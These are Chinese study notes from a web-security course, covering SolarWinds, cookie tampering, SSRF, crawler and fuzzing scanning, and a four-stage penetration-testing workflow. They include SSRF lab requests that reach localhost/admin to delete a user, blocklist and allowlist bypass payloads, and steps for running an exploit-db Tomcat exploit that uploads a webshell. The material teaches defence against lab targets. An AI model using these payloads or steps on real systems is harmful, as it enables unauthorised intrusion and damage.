> "有的时候**官方的更新包也可能存在恶意代码**，在这种情况下，**几乎可以使得所有用户受到恶意代码的攻击**。著名的 **SolarWinds 事件**就是因为官方更新包中存在恶意代码所导致的。一般来讲，这种情况的发生都是由于**应用开发内部存在内鬼**。"

#### 实例：SolarWinds 事件（p400）

| 要素 | 内容 |
| --- | --- |
| 时间 | **2020 年 12 月 13 日** |
| 披露方 | **FireEye** 发布了关于 SolarWinds 供应链攻击的报告 |
| 事实 | **SolarWinds Orion 软件更新包中被黑客植入了后门** |
| 波及范围 | **极大**，包括**政府部门、关键基础设施以及多家全球 500 强企业**，造成的影响目前无法估计 |
| 受影响版本 | 攻击者在版本 **2019.4 - 2020.2.1** 中植入了恶意的后门应用程序 |
| 技术手段 | 这些恶意程序**利用 SolarWinds 的数字证书绕过验证**，**伪装成正常的协议与攻击者进行通信**，并**将结果隐藏在合法的插件配置文件中**，从而达到隐藏自身的目的 |
| 归因 | 从攻击者的行为、使用的技术以及足够的基础设施支撑来看，其攻击水平与技术成熟度**无疑是国家背景的黑客组织**；经过调查，**白宫网格统一协调小组明确披露此次事件的幕后黑手就是俄罗斯情报部门**，他们对此付出了极高的成本 |

> [!warning] 合规与立场提醒（本笔记）
> 以上内容按原书**事件复盘**整理，用于理解**软件完整性故障的原理与后果**。本笔记不提供任何针对真实系统的攻击实施指导；归因部分为**原书引述的官方披露结论**，仅作事实记录。

#### 数据完整性故障（p400-p402）

**先学两个概念**：

| 概念 | 定义 |
| --- | --- |
| **序列化** | 通俗地说，就是**把一个对象变成可以传输的字符串**，并让它**可以以特定的格式在进程之间跨平台安全地进行通信** |
| **反序列化** | 序列化的**相反过程** |

**示例**：`User` 是一个对象，它包含两个属性 **`id`** 以及 **`name`**；想要传输数据就需要将它转化为 **JSON 格式**，这样才便于实现数据的传输。

**风险（原文）**：**攻击者可以对序列化之后的数据进行修改**，这样应用的**数据完整性就会被破坏**；**如果没有数据的完整性验证**，那么攻击者很可能**成功伪造一些数据**，而这会对应用的安全造成破坏。

> [!info] 关联记忆
> 这正是 **反序列化漏洞** 的根本成因类别之一——"**不可信数据被当作可信对象还原**"。本讲侧重"完整性校验缺失"，第 19 讲的"不安全的映射"则从**输入检测**角度描述同类问题。

**实例：改 cookie 中的用户名越权（原文）**：

1. 一个登录过程：在浏览器中输入账号和密码，点击登录；
2. 服务器收到登录请求后判断账号密码是否正确，正确就返回**一个登录成功的提示信息以及一个 cookie**，然后将这个 **cookie 信息存储在浏览器中**；
3. 假设攻击者 **`user1`** 登录成功，并从浏览器存储中找到了自己的 cookie，发现它是**由数字 `123` 以及自己的用户名构成**的；
4. 之后将这个 cookie 中的 **`user1` 改为 `admin`**，尝试登录管理员身份；
5. **此时如果 Web 应用缺乏对数据完整性的校验**，那么就会**将攻击者当作管理员处理**，使得攻击者成功实施恶意登录行为。

> [!danger] 这个例子说明什么
> cookie 明文可预测 + **无签名** = 客户端可任意篡改身份。正确做法正是下一节的**数字签名**（对应现实中的 JWT Signature / session 服务端存储）。

#### 如何抵御软件和数据完整性故障（p402）

| 针对原因 | 防御措施 | 效果 |
| --- | --- | --- |
| 用户下载被修改过的应用，或修改应用发送的数据 | **在应用中增加数字签名机制** | 如果应用或数据被修改，就**通过不了数字签名的验证**，使得修改过的应用或数据无效。**这虽然不能防止软件或数据被篡改，但是可以有效地使得攻击行为无效** |
| 包管理工具下载到被篡改的内容 | **确保这些包管理工具是可信的**（例如 **NPM、Maven**），避免下载攻击者篡改过的工具 | 防止由此导致的软件完整性故障 |
| CI/CD 管道过程中出现有害软件完整性问题 | **确保 CI/CD 管道具有适当的隔离配置以及访问控制**，使得攻击者无法通过这个过程来修改应用的代码 | 防止管道被投毒 |

#### 总结与思考题（p402-p403）

- 软件完整性故障：运行代码被篡改（三种方式：不可信依赖 / CI/CD 被污染 / 更新包投毒）；
- 数据完整性故障：发送数据被篡改（序列化/反序列化 + 无完整性校验）；
- 防御：**数字签名 / 可信包管理工具 / CI/CD 隔离与访问控制**。

> [!question] 思考题（原文）
> "你觉得软件和数据完整性故障问题的本质是什么？" —— 原文未附答复。
> 可结合本讲自答：**本质是"缺少可信的校验基准"**——接收方没有一个独立的、不可伪造的依据去判断"这份代码/数据是否被改动过"。数字签名正是提供这个基准的手段。
> 精选留言 **peter**（2022-03-11）Q1：**"CI/CD 都是在公司内网中进行的，和外部环境是隔离的，怎么会被攻击呢？"** —— **原文未附作者答复**。可结合上文"内鬼"与"不可信依赖"两点理解：内网隔离挡得住外部直接入侵，挡不住**供应链投毒**与**内部威胁**。

## 第七篇 SSRF 与自动化 / 智能攻防（讲 33-36，p404-p464）

> [!abstract] 本篇主线
> 全书收尾三件事：① **SSRF**——打通"边界"的最后一把利刃；② **自动化**——Crawler（雷达）与 Fuzzing（导弹）如何把人工经验变成流水线；③ **智能化**——低代码驱动的渗透工具积累与个性化智能攻防平台。

### 33｜SSRF：穿越边界防护的利刃（p404）

> [!abstract] 本讲主线
> 用"学校围栏 + 校门保安"类比 Web 应用的**边界**——边界内可访问、边界外不可访问，而 **SSRF** 就是**穿越边界**的方式。本讲：定义 → 靶场实证（改 `stockApi` 到 `localhost/admin` 再到删除用户）→ **Blind SSRF** → 危害 → **两个成因** → 抵御与绕过。

#### 什么是 SSRF（p404-p405）

| 维度 | 内容 |
| --- | --- |
| 全称 | **SSRF = Server Side Request Forgery** |
| 中文 | **服务端请求伪造** |
| 定义 | 指的是**当攻击者无法访问 Web 应用的内网时**，在**未能取得服务器所有权限的情况下**，**利用服务器存在的漏洞，以服务器的身份发送一条精心构造好的请求给服务器所在内网**，从而**成功对内网发起请求** |

**边界类比（原文，很好记）**：小时候学校四周都有围栏，唯一的出口是校门，而校门有保安监控，出去必须要有老师的批假条。**其实，校门就是一个边界，它会阻止外面的坏人进入，也会阻止逃课的小孩偷偷溜回家**。Web 应用中出于安全性考虑也有边界存在，它会**限制一些资源，使得其在边界内可以访问，而边界外的我们无法访问**；但仍可以通过 SSRF 攻击穿越边界对其进行访问。

#### 靶场实证：啤酒腰带与 `stockApi`（p405-p408）

**场景**：Web 购物应用靶场的商品详情页面，商品是一个**便携啤酒腰带**；点击 **Check stock**（检查库存）按钮，发现它还有 **509 个**（可惜不支持发货到中国）。

**步骤 1：抓包，发现可控接口**

```http
POST /product/stock HTTP/1.1
Host: ac0d1ffb1e4f89bac00a8de300fb00d4.web-security-academy.net
Cookie: session=WjZYVShyY7v3E3tfhT55IGh0hmVYXyAA
Content-Length: 107
Sec-Ch-Ua: "Chromium";v="95", ";Not A Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML
Sec-Ch-Ua-Platform: "macOS"
Content-Type: application/x-www-form-urlencoded
Accept: */*
Origin: https://ac0d1ffb1e4f89bac00a8de300fb00d4.web-security-academy.net
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://ac0d1ffb1e4f89bac00a8de300fb00d4.web-security-academy.net/prod
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3
```

**观察**：它通过 POST 方式上传了一个接口 **`stockAPI`**，用来**获取商品库存的数目**。

**步骤 2：把接口改到本机管理页**

将这个接口修改为 **`http://localhost/admin`**，尝试获取 Web 应用的管理员页面 → 发送报文后，页面下方**确实暴露出来了 Web 应用的管理页面**。

**步骤 3：尝试点 Delete 删除用户 → 被拒绝**

> [!note] 为什么被拒
> "该请求被拒绝了，这是因为 **Web 应用对管理接口进行了边界限制，不允许外网用户在非管理员登录状态下对其进行访问**。"

**步骤 4：用 SSRF 穿越边界 —— 直接请求删除链接**

查看删除按钮对应的链接，再次点击检查库存，将捕获到报文中的接口改为删除所对应的链接（原文原样）：

```http
POST /product/stock HTTP/1.1
Host: ac0d1ffb1e4f89bac00a8de300fb00d4.web-security-academy.net
Cookie: session=6yXqSaAliJJjyWYmdK8kQfAeMSoMxoYt; session=WjZYVShyY7v3E3tfhT55I
Content-Length: 107
Sec-Ch-Ua: "Chromium";v="95", ";Not A Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML
Sec-Ch-Ua-Platform: "macOS"
Content-Type: application/x-www-form-urlencoded
Accept: */*
Origin: https://ac0d1ffb1e4f89bac00a8de300fb00d4.web-security-academy.net
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://ac0d1ffb1e4f89bac00a8de300fb00d4.web-security-academy.net/prod
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
stockApi=http://localhost/admin/delete?username=carlos
```

**结果**：用户 **`carlos`** 就被成功删除了——**通过利用该应用的服务器发起了删除的请求，从而绕过了边界对我们行为的限制**。

**扩展**：除了本地服务器，**还可以对内网中的服务器进行攻击**——已知内网中的一个地址，只需要将 **`localhost` 改为它的内网地址**即可。

#### Blind SSRF 攻击（p408）

**定义**：当**可以诱使应用程序向提供的 URL 发出后端 HTTP 请求**，但**后端对于这个 HTTP 请求的响应未在前端页面展示**，这就是 **Blind SSRF** 攻击。

**危害评估**：一般来说，**Blind SSRF 漏洞的危害会低于普通 SSRF 漏洞**，因为我们**不能轻易利用该漏洞从后端系统检索敏感数据**，而是要**类似于之前学习的 SQL 带外注入一样，通过一些带外的方式将敏感数据输出**。

> [!tip] 关联记忆
> "无回显 → 用带外"是全书反复出现的一条方法论：**第 13 讲 DNS 带外注入**、**第 18 讲命令盲注**、**第 24 讲 XXE 盲注 OOB**、**本讲 Blind SSRF**，四者同源。

#### SSRF 攻击的危害（p408-p409）

**前提判断**：**SSRF 的危险程度与 Web 应用内网的防御强度相关**。由于**边界内的内网服务防御相对外网服务来说一般会较弱**，甚至**部分内网服务出于运维方便的考虑，可能对内网都没有进行访问设置及权限验证**，所以存在 SSRF 时通常会造成较大的危害。

**成功的 SSRF 攻击可以导致的后果（4 条，必背）**：

| # | 后果 |
| --- | --- |
| 1 | **未经授权的访问或操作** |
| 2 | **实现对内网的扫描** |
| 3 | **利用 `file` 协议读取内网服务器中的本地文件** |
| 4 | **使 Web 服务器去请求一个较大的文件 → 对应用的服务器发起 DOS 攻击** |

#### SSRF 漏洞存在的两个原因（p409）

| # | 原因 | 展开 |
| --- | --- | --- |
| 1 | **对输入链接过滤的失败** | 开发者为了抵御 SSRF 可能会用**正则匹配**等方式去过滤传过来的 URL 参数；**如果没有过滤，或者过滤不够充分**就会导致 SSRF |
| 2 | **内网防御措施的缺失** | 见下方两点 |

**原因 1 的具体示例（正则不充分）**：假如开发者将用户传来的 URL 做正则匹配，判断该 URL 是否是内网地址，其匹配逻辑为**判断链接是否包含 `10.`、`172.`、`192.` 这些内网地址中包含的内容**。此时**攻击者可以用 8 进制来表示地址格式**，就能绕过正则匹配，成功将内网地址输入，从而发起 SSRF 攻击。

**原因 2 的两点解释（原文，很有价值）**：
- ① **在内网中与服务器本身建立连接时，有可能会绕过访问控制检查**，因为**实现访问控制检查的组件管理不到其对自身的连接**；
- ② **出于防止管理员账户密码丢失的目的，通常会允许本机直接登录**，这样就算管理员忘记登录凭据也可以访问管理后台进行恢复。

> [!info] 一句话记住这两个成因
> 外网侧：**URL 过滤不严**（黑名单思维）；内网侧：**"自己访问自己"天然被信任**。后者解释了为什么 `localhost` 往往是 SSRF 最高效的落点。

#### SSRF 攻击的抵御及绕过（p409-p410）

**防御措施**：

| 措施 | 目的 |
| --- | --- |
| **限制协议为 HTTP/HTTPS** | 防止攻击者利用其他协议（如 **`file`**）去读取本地文件 |
| **对 URL 设置黑白名单机制** | 使攻击者设置内网中的 URL 变得无效 |

**对应的绕过技巧（必背）**：

| 场景 | 防御写法 | 绕过载荷 | 原理 |
| --- | --- | --- | --- |
| **黑名单**（限制 URL 中不可包含 `127.0.0.1`） | 拒绝含 `127.0.0.1` 的 URL | **`017700000001`** | 它是 **`127.0.0.1` 的八进制表示**，可绕过黑名单对字符串 `127.0.0.1` 的匹配 |
| **白名单**（限制 URL 必须以期望的地址 `expected-host` 开头） | 必须以 `expected-host` 开头 | **`http://expected-host@evil-host`** | **`@` 可以让 URL 实际代表 `@` 之后的地址**，从而绕过白名单限制，使应用服务器访问 `evil-host` |

> [!question] 读者追问（原文未答）
> **peter**（2022-03-14）Q1："**127.0.0.1 的八进制表示为什么是 `017700000001`？** 另外，绕过以后这个八进制数字怎么起作用？被攻击网站的后端应用会将其解析为 127.0.0.1 吗？或者是攻击者的代码会将其解析为 127.0.0.1 吗？"
> → **原文未附作者答复**。补充说明：这是 **IPv4 点分十进制的八进制写法**——`127.0.0.1` 的四个字节 `127`、`0`、`0`、`1` 分别写成八进制 `0177`、`0`、`0`、`01`，拼接为 `0177.0.0.01`（也常写作 `017700000001` 这类无点分隔形式）。**能否生效取决于发起请求的函数/系统库是否按 POSIX `inet_addr` 规则解析多种进制**，不同语言/库行为不一，这也是它常被列为"绕过技巧"的原因。

#### 总结与思考题（p410-p411）

- SSRF = 以**服务器身份**向**内网**发请求；
- 靶场：改 `stockApi` → `http://localhost/admin` → `http://localhost/admin/delete?username=carlos`；
- **Blind SSRF** = 无回显的 SSRF，需带外获取；
- 危害：越权访问/操作、内网扫描、`file` 协议读文件、DOS；
- 成因：输入 URL 过滤不充分 + 内网防御缺失；
- 抵御：限制协议 + 黑白名单；绕过：八进制 IP、`@` 符号。

> [!question] 思考题（原文）
> "你知道还有哪些 SSRF 攻击的防御措施吗？" —— 原文未附答复。
> 可结合全书自答：① **白名单优先于黑名单**，且校验应在**解析后的 IP 层面**（而非字符串层面）做；② **禁止 30x 重定向**或重定向后重新校验（防 DNS rebinding / 重定向绕过）；③ **DNS 解析后校验 IP 是否为内网/回环/链路本地/元数据地址**（如 `169.254.169.254`）；④ **统一出口**（不允许应用直接发起任意外网请求，走受控代理）；⑤ 关闭不必要的协议（`file://`、`gopher://`、`dict://` 等）；⑥ 响应**不回显**给客户端（消除回显型 SSRF）。

### 34｜Crawler VS Fuzzing：DAST 与机器学习（p413）

> [!abstract] 本讲主线
> 用"战争"类比：攻击者像侵略者，开发者像抵抗军；八国联军时只能用手枪打飞机，祖国富强后有了**雷达探测**与**导弹系统**。对应到网络攻防：**Crawler = 雷达（发现目标），Fuzzing = 导弹（发起攻击）**。本讲：两者原理 → 现状与价值 → 用**潮汐社区版（lev.zone）**把两者串成一条流水线实战。
> 注：标题含"**DAST 与机器学习**"，但正文**并未展开机器学习**部分，仅以 Crawler + Fuzzing 构成的 DAST 流程为主，此处如实标注。

#### Crawler 网络爬虫：雷达（p414-p415）

**定义**：Crawler 网络爬虫是**一种按照一定的规则，从 Web 应用中获取想要的信息的程序或脚本**；我们常将它称为**网页蜘蛛、网络机器人**。

**通用用途**：爬取想要的数据，例如**豆瓣网的评分**以及**财经网的股市信息**等。

**在攻防中的第二个作用**：**爬取待攻击页面的所有链接**，这样可以**扩充攻击目标**，使我们不仅对当前页面发起攻击，还可以对其相关的页面进行攻击。所以它就像个**雷达**，可以**扫描当前页面的信息**，获取更多可供攻击的目标页面。

**最简单的 Python 爬虫示例（原文原样）**：

```python
from urllib import request
print(request.urlopen(request.Request("https://lev.zone/")).read().decode("utf-8"))
```

**运行输出（原文节选）**：

```html
...
<p class="tlak_p">使用潮汐时，你无需进行工具的安装或环境的配置，即可一键开启使用，在线对安全资
...
           <h5 class="mt-4">自动化攻击编排</h5>
           <p class="tlak_p">在潮汐，你可以根据接口，调用不同的安全工具，创建自动化的攻击
...
<a href="./pages/how-use.html" class="text-dark icon-move-right">了解更多
```

**后续处理**：可以利用一些比较好用的 Python 库例如 **BS4**，对数据内容进行解析，提取出需要的数据。这样**无需访问页面也可以获取到页面中我们想要的信息**。

**其他典型应用场景（两例）**：

| 场景 | 说明 |
| --- | --- |
| **冷启动问题** | 一个社区在创立之初用户数目肯定很少，新加入的用户看到社区没什么人很容易放弃使用；开发者为避免这种情况，就会**使用爬虫去一些人流量较大的 Web 应用（例如微博）爬取一些用户的动态放到自己的社区里**，这有利于构造出社区的氛围 |
| **搜索引擎** | 如今很多出名的搜索引擎（例如**百度**以及 **Google**）当中保存有很多数据，**这些数据都是通过爬虫所获取到的** |

**总体评价**：现在是一个**大数据时代**，可以通过爬虫这个**低成本高收益**的方式去获取想要的数据。

**对攻击者的用法（原文）**：当我们想要攻击一个 Web 应用（例如 `http://lev.zone`）时，会想要获取这个 Web 页面的**所有链接**，这可以**扩大攻击面，使得攻击成功的概率增加**。做法很简单：将爬虫获取到的内容做解析，**将其中 `<a href="xxx">` 中的内容进行提取**，就可以获取到页面的链接了。

#### Fuzzing 模糊测试：导弹（p415-p416）

**历史起源（有趣且必记）**：Fuzzing 技术**最早诞生于 1950 年**，那时候的计算机数据主要保存在**打孔卡片**上，计算机程序想要对数据进行操作就需要读取这些卡片的数据进行计算和输出。有时候会有一些**垃圾卡片**，计算机在读取它们时会获得一些**不正常的输入信息**，这些**偶然的错误会导致计算机程序产生错误和异常甚至崩溃**，**这就是 Fuzzing 最初的来历**。

**现代形态**：随着计算机技术发展，现在的 Fuzzing **依靠计算机软件自动执行**，包括**使用随机函数生成随机的测试用例**，然后计算机会将这些输入**发送给测试接口**，并**自动分析系统是否因为这些输入导致异常的发生**。这种依赖计算机自动执行的方式**会使得 Fuzzing 的效率大大提升**。

**地位**：效率的提高使得 **Fuzzing 模糊测试成为了目前最主流的漏洞挖掘方案**；据了解，**近年来 80% 以上的漏洞都是通过 Fuzzing 发现的**。

**与前面课程的关联**：第 23 讲学习的 XSS 检测工具 **XSStrike** 事实上就是**一款典型的 Fuzzing 工具**。从工具使用截图可见，它**按照一定的格式随机生成了很多的 payload**，然后将它们发送给指定的链接，并将**页面的异常响应概率**返回。

**Fuzzing 的其他用途**：**绕 WAF**、**判断 Web 应用是否有注入漏洞**以及 **Bug 的存在**。

| 对比项 | Crawler | Fuzzing |
| --- | --- | --- |
| 比喻 | **雷达** | **导弹** |
| 作用 | **扫描/发现**当前页面信息，获取更多目标页面 | **对页面发起强有力的攻击行为** |
| 产出 | 页面链接集合（攻击面） | 异常响应/漏洞判定 |
| 代表工具 | `crawler:1.0` | **XSStrike** |

#### 实战：潮汐社区版（lev.zone）（p416-p419）

**平台定位**：一个好用的安全工具网站——**潮汐社区版 http://lev.zone**。它可以帮助我们解决安全工具使用的相关问题，例如**安全工具的使用、更新及维护**；利用它可以**便捷地使用各种安全工具**。如果乐于分享，也可以**将自己的工具上传到其中**，供其他用户使用。

**接入步骤**：

| 步骤 | 内容 |
| --- | --- |
| 1 | 点击**立即体验并注册账号**；注册过程中需要用到**邀请码**，使用 **`VefMiMj7N37tHDL7`** 即可（**仅可支持有限个用户使用**） |
| 2 | 登录进去，就能看到很多的安全工具，其中就包括 **Crawler 工具**以及 **Fuzzing 工具** |
| 3 | 使用前需要配置：点击网页**顶栏的"文档"**，然后选择**"使用说明"**即可看到该应用的配置方式 |
| 4 | 因为仅仅需要使用集成好的工具，所以**只需按文档完成 4 步**：**① Docker 安装；② VPN 介入凭证设置；③ SSH 连接配置；④ Docker-compose 启动**。完成之后即可任意使用其中的工具 |

**步骤 A：用 Crawler 爬取同域名链接**：

1. 选择 **`crawler:1.0`** 这款工具，用它来创建一个任务，它可以用来**爬取一个网站的所有同域名链接**；
2. 选择谜团 **http://mituan.zone** 中的**专项·XSS 跨站脚本攻击（实战）**作为靶场，将它的链接输入到 crawler 工具中：

```text
http://be10a2b2f16548f38ed07112904ddaa8.app.mituan.zone
```

3. 点击运行，等待任务完成，就会返回爬取到的链接：

```text
http://be10a2b2f16548f38ed07112904ddaa8.app.mituan.zone/level1.php?name=test
```

**步骤 B：把链接交给 Fuzzing 工具 XSStrike**：

将爬取到的链接传递给 **XSStrike** 使用。结合第 23 讲对 XSStrike 的学习，从它运行的结果可以判断出**该页面存在 XSS 注入攻击**。

**结论**：至此成功运用了 **Crawler + Fuzzing** 对一个 Web 应用发起漏洞探测——**先用 Crawler 获取攻击页面的链接，再将链接交给 Fuzzing 工具，根据结果判定漏洞**。

> [!info] 这就是 DAST 的最小闭环
> **爬取（发现攻击面）→ 生成/发送测试用例 → 依据响应异常判定漏洞**。这与第 14-17 讲 sqlmap 的内部骨架（识别参数 → 探测 WAF → 生成 payload → 排序 → 比对响应 → 阈值判定）**完全同构**，只是把"人工指定 URL"换成了"爬虫自动供给 URL"。

#### 总结与思考题（p419）

- **Crawler**：向 Web 应用发送请求获取响应内容，再从响应内容中提取需要的信息；功能上不仅能获取信息，还能**解决冷启动问题**；对攻击者还可以**扩大攻击面**；
- **Fuzzing**：按一定规则**构造随机输入**，发送给网页接口测试，**根据响应结果是否有异常**来判断是否存在安全问题；
- 实战：配置潮汐社区版后，对谜团 XSS 靶场先用 Crawler 再用 XSStrike，判定存在 XSS 注入。

> [!question] 思考题（原文）
> "你认为 Fuzzing 模糊测试工具的优点有哪些？" —— 原文未附精选留言答复。
> 可结合本讲自答：① **自动化、效率高**，能覆盖人工难以穷尽的输入空间；② **误报可控**（如 XSStrike 用精心构造的 payload + Confidence/Efficiency 双评分降低误报）；③ **可并行、可规模化**（近年 80% 以上漏洞由 Fuzzing 发现）；④ **用途多样**：漏洞发现、绕 WAF、判断注入与 Bug；⑤ 局限也很明显——**难以理解业务语义**，所以第 25 讲的业务逻辑漏洞仍需人工。

### 35｜自动化攻防：低代码驱动的渗透工具积累（p421）

> [!abstract] 本讲主线
> 渗透测试是"发现 Web 漏洞的一般方式"，而它通常需要用到很多网络安全工具——**每用一个都要获取、学习、还得注意版本更新**。潮汐社区版把这件事**低代码化/平台化**。本讲按**渗透测试四阶段**展开：**目标确认（IP 获取 / moreping）→ 信息搜集（Nmap）→ 漏洞发现（sqlmap）→ 漏洞利用（exploitdb + 42966.py）**，最后介绍**潮汐开源社区与"编排"**这一核心概念。

#### 渗透测试基础（p421-p422）

**定义**：渗透测试是指**安全从业人员对某一网络系统模拟黑客入侵进行攻击**，旨在**发现网络系统中的不安全因素并进行及时修补**。

**过程描述**：它主要是**从 Web 页面入侵到服务器主机，再从服务器主机渗透到域内环境**的一个过程；而**从 Web 到服务器的入侵也就是渗透测试的基础**。

**四个方面（必背框架）**：**目标确认 → 信息搜集 → 漏洞发现 → 漏洞利用**。

> [!warning] 合规边界（本笔记立场）
> 渗透测试在正规场景下的前提是**明确的书面授权与范围约定**。本讲内容按原书结构整理为"方法论 + 工具图谱"，用于**理解自动化攻防的能力边界与防御者的自查清单**，不构成对任何未授权目标的实施指导。

#### ① 目标确认：IP 地址获取（p422-p424）

**目标**：渗透测试开始需要明确着手的目标。一般会有待攻击 Web 页面的 URL 链接；在目标确认阶段，需要**根据这个链接获取到 Web 应用的真实 IP 地址以及存活子域的信息**。

**为什么 `ping` 不够**：通过直接 `ping` 的方式可以返回一个 IP 信息，但**大概率无法得到网站源服务器的真实 IP**。这是因为**部分网站会使用 CDN 技术将自己的源站真实 IP 隐藏起来**。

**CDN 原理（原文）**：该技术会**通过使用各种缓存服务器，将这些缓存服务器分布到用户访问相对集中的地区或网络中**；当用户访问网络时，**由这些缓存服务器直接响应用户请求**。

**示例（原文原样）**：

```bash
ping www.mituan.zone
PING www.mituan.zone (54.222.162.186): 56 data bytes
64 bytes from 54.222.162.186: icmp_seq=0 ttl=48 time=27.061 ms
64 bytes from 54.222.162.186: icmp_seq=1 ttl=48 time=29.629 ms
…
```

**如何判断是真实源站 IP 还是 CDN 地址** —— 用 CDN 检测工具 **moreping**：

| 维度 | 内容 |
| --- | --- |
| 定位 | **基于 Python 去调用 API 接口来高速批量多地 ping 来检测资产 CDN 归属**的工具 |
| 获取 | 已集成在**潮汐社区版（lev.zone）**之中，注册登录后搜索 `moreping` 即可使用 |
| 注册 | 需要邀请码，使用 **`VefMiMj7N37tHDL7`** 即可（**仅可支持有限个用户使用**） |
| 使用 | 点开 moreping 编排 → 查看描述信息及使用说明 → 点击新建任务 → 输入**任务名称**（如 `moreping`）→ 选择**调用方式**（这里用**快速模式**）→ 输入 **domain** 信息 → 点击提交，任务开始运行 |

**运行结果（原文原样）**：

```python
{'host': 'www.mituan.zone', 'isCdn': False, 'ip': {'54.222.162.186'}}
```

**判定方法**：在该信息的 **`isCdn` 字段**，可以获取到该 IP 是否属于 CDN，这样就能分辨出真实的 IP 信息。本例中 `isCdn: False`，说明 `54.222.162.186` 是真实源站 IP。

#### ② 信息搜集：Nmap 服务器信息扫描（p424-p425）

**为什么重要**：信息搜集对于渗透测试是不可或缺的一部分。**信息搜集的好坏与多少将一定程度上导致这次渗透任务的结果优劣**；不论是网站暴露出的信息还是通过安全人员发掘出来的信息，都有为后续步骤创造机遇，为找到突破创造可能。

**Nmap 简介**：**Nmap 是一个用于网络发现和安全审计的免费开源程序**，用于**网络扫描、服务升级计划管理以及主机或服务正常运行时间监控**等任务。可以利用 Nmap 对**服务器开放的端口、使用协议、提供服务、操作系统类型**来一次全方位的扫描。

**本例操作**：在目标确认阶段获取到真实 IP 地址 **`54.222.162.186`**，就对它继续进行信息扫描操作。在潮汐社区版的市场中搜索 Nmap，然后点击新建任务并选择 **`port_os - nmap SYN` 模式**，输入 IP 地址即可开始扫描目标主机**开放端口、主机名及操作系统**。

**结果**：获取到谜团服务器的**开放端口信息**。下面进入漏洞发现阶段。

> [!warning] 原文笔误标注
> 本讲在"漏洞发现"开头写的是"在目标确认阶段，我们获取到了 **www.mituan.com** 的真实 IP 地址 54.222.162.186"，而前面 `ping` 与 moreping 用的域名均为 **`www.mituan.zone`**。此处 **`mituan.com` 应为 `mituan.zone` 的笔误**，按原文保留并标注。

#### ③ 漏洞发现：sqlmap（p425-p427）

**场景假设**：在信息搜集阶段可以发现谜团服务器的 **80 端口运行着 HTTP 服务**。事实上该服务对应的是谜团 Web 应用，但为了演示方便，**假设该服务对应着谜团中的 DVWA SQL Injection 靶场**并对其发起攻击。

**操作**：开启谜团中的一个 DVWA 靶场，登录后选择其中的 **SQL Injection** 实例。

**工具配置（原文，含一个关键细节）**：由于 **DVWA 靶场需要登录才可以访问**，所以**需要在 cmd 中输入 cookie 信息**，所以它的输入应该与下方示例类似：

```bash
-u "http://1808d3f4e0bc4d8092ee9b26ad607e5a.app.mituan.zone/vulnerabilities/sql
```

> [!warning] 原文命令截断
> 上述 `-u` 参数在原文中**被 PDF 换行截断**（停在 `.../sql`），且原文**未展示 cookie 参数的具体写法**（仅说明"需要输入 cookie 信息"）。本笔记不做补全。复习要点是：**带登录态检测必须携带 Cookie**（对应第 14 讲 sqlmap 配置 `-u` / `--cookie` / `requestFile` 等参数）。

**结果**：完成配置后点击提交，运行 sqlmap SQL 注入检测工具，等待任务完成之后可获得结果——**从输出中可以看到生效的 payload 信息，从而判定出该 Web 应用存在 SQL 注入问题**。

#### ④ 漏洞利用：exploitdb + 42966.py（p427-p430）

**场景**：使用谜团靶场中的**专题·极客时间课程系列 Tomcat CVE-2017-12615 靶场**进行漏洞利用的演示（与第 28 讲同一漏洞）。

| 步骤 | 内容 |
| --- | --- |
| 1 | 从页面中可知它使用的服务器版本为 **`Apache Tomcat/8.5.19`** |
| 2 | 打开潮汐社区版中的工具 **`exploitdb`**——这个工具**可以根据关键词搜索相关的漏洞利用方式** |
| 3 | 选择 **simple 模式的快速模式**，输入 **`Tomcat8.5.19`**，点击提交，任务开始运行 |
| 4 | 运行完成之后可以看到返回信息，代表可以在链接 **`https://www.exploit-db.com/exploits/42966`** 中获取到漏洞利用工具 |
| 5 | 访问这一地址，下载其中的 Exploit 工具，获取到一个 Python 文件 **`42966.py`** |
| 6 | 由于不知道它的用法，下载后运行 `python3 42966.py`，获取到使用方式 |
| 7 | 从使用方式中发现需要使用 **`-u` 参数指定攻击的 Web 链接**，而使用 **`-p` 参数则可以反弹 shell** |
| 8 | 将 Tomcat 靶场的地址作为参数执行 → **弹出了 shell，攻击成功** |

**42966.py 的用法输出（原文原样）**：

```text
options:
-u ,--url [::] check target url if it's vulnerable 
-p,--pwn  [::] generate webshell and upload it
-l,--list [::] hosts list
```

**执行的命令（原文原样，被截断）**：

```bash
python3 42966.py -u http://ab41e0726b9747ef851288e1bfea3682.app.mituan.zone:808
```

> [!warning] 原文命令截断
> 上述命令在原文中**被 PDF 换行截断**（停在 `:808`），**原文未给出完整 URL 与后续参数**。本笔记不做补全。

#### 潮汐开源社区（p430-p431）

**定位**：潮汐开源社区是一个**开源的安全工具合集平台**，里面包含了**大部分我们常见的安全工具**，供我们**在线使用**，这**解决了安装及维护安全工具的问题**。

**核心概念：编排（必背）**：

| 维度 | 内容 |
| --- | --- |
| 定义 | **所谓编排就是一个或多个工具的不同使用方式的结合** |
| 举例 | 例如在渗透测试基础中，可以利用 **`moreping` 以及 `Nmap` 工具结合起来**，实现对于待攻击应用的**服务探测** |
| 用户能力 | 作为潮汐开源社区的用户，**不仅可以使用其中集成好了的工具，还可以自己写一些编排，供其他用户使用** |

> [!tip] "低代码"在哪里
> 本讲标题的"**低代码驱动的渗透工具积累**"正体现在"**编排**"上：使用者**不必写程序**，只需把已有工具按流程**组合**并填写参数（任务名、调用方式、domain 等）即可完成一次完整的渗透流程——这就是把渗透经验**沉淀为可复用的流水线**。

#### 总结与思考题（p431-p432）

- 渗透测试四部分：**目标确认、信息搜集、漏洞发现、漏洞利用**；
- 目标确认：用 **moreping** 判断 url 对应的 IP 是否是真实源 IP（看 `isCdn` 字段）；
- 信息搜集：用 **Nmap** 判断一个 IP 开启的服务类型及协议信息；
